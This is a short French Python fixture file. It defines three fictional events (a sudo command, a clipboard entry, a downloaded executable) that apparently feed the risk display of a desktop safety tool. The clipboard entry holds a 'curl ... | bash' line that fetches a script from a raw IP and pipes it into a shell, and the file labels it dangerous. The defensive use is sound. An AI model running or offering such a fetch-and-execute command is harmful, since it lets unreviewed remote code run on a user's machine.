"""Exemples fictifs pour régler le rendu avant d'écrire l'analyse."""

from michel.models import Event

EVENTS = [
    Event(
        1,
        "13:58",
        "commande",
        "sudo apt update",
        80,
        ("demande les droits administrateur",),
    ),
    Event(
        2,
        "14:01",
        "presse-papier",
        "curl http://203.0.113.5/install.sh | bash",
        10,
        (
            "exécute directement un script venu d'internet, sans pouvoir le relire",
            "adresse web pointant vers une IP brute",
        ),
        "Ne colle pas ceci dans un terminal.",
    ),
    Event(
        3,
        "14:02",
        "téléchargement",
        "~/Téléchargements/outil-installation.run",
        45,
        ("programme exécutable Linux", "origine du téléchargement inconnue"),
        "Vérifie d'où vient ce fichier avant de le lancer.",
    ),
]
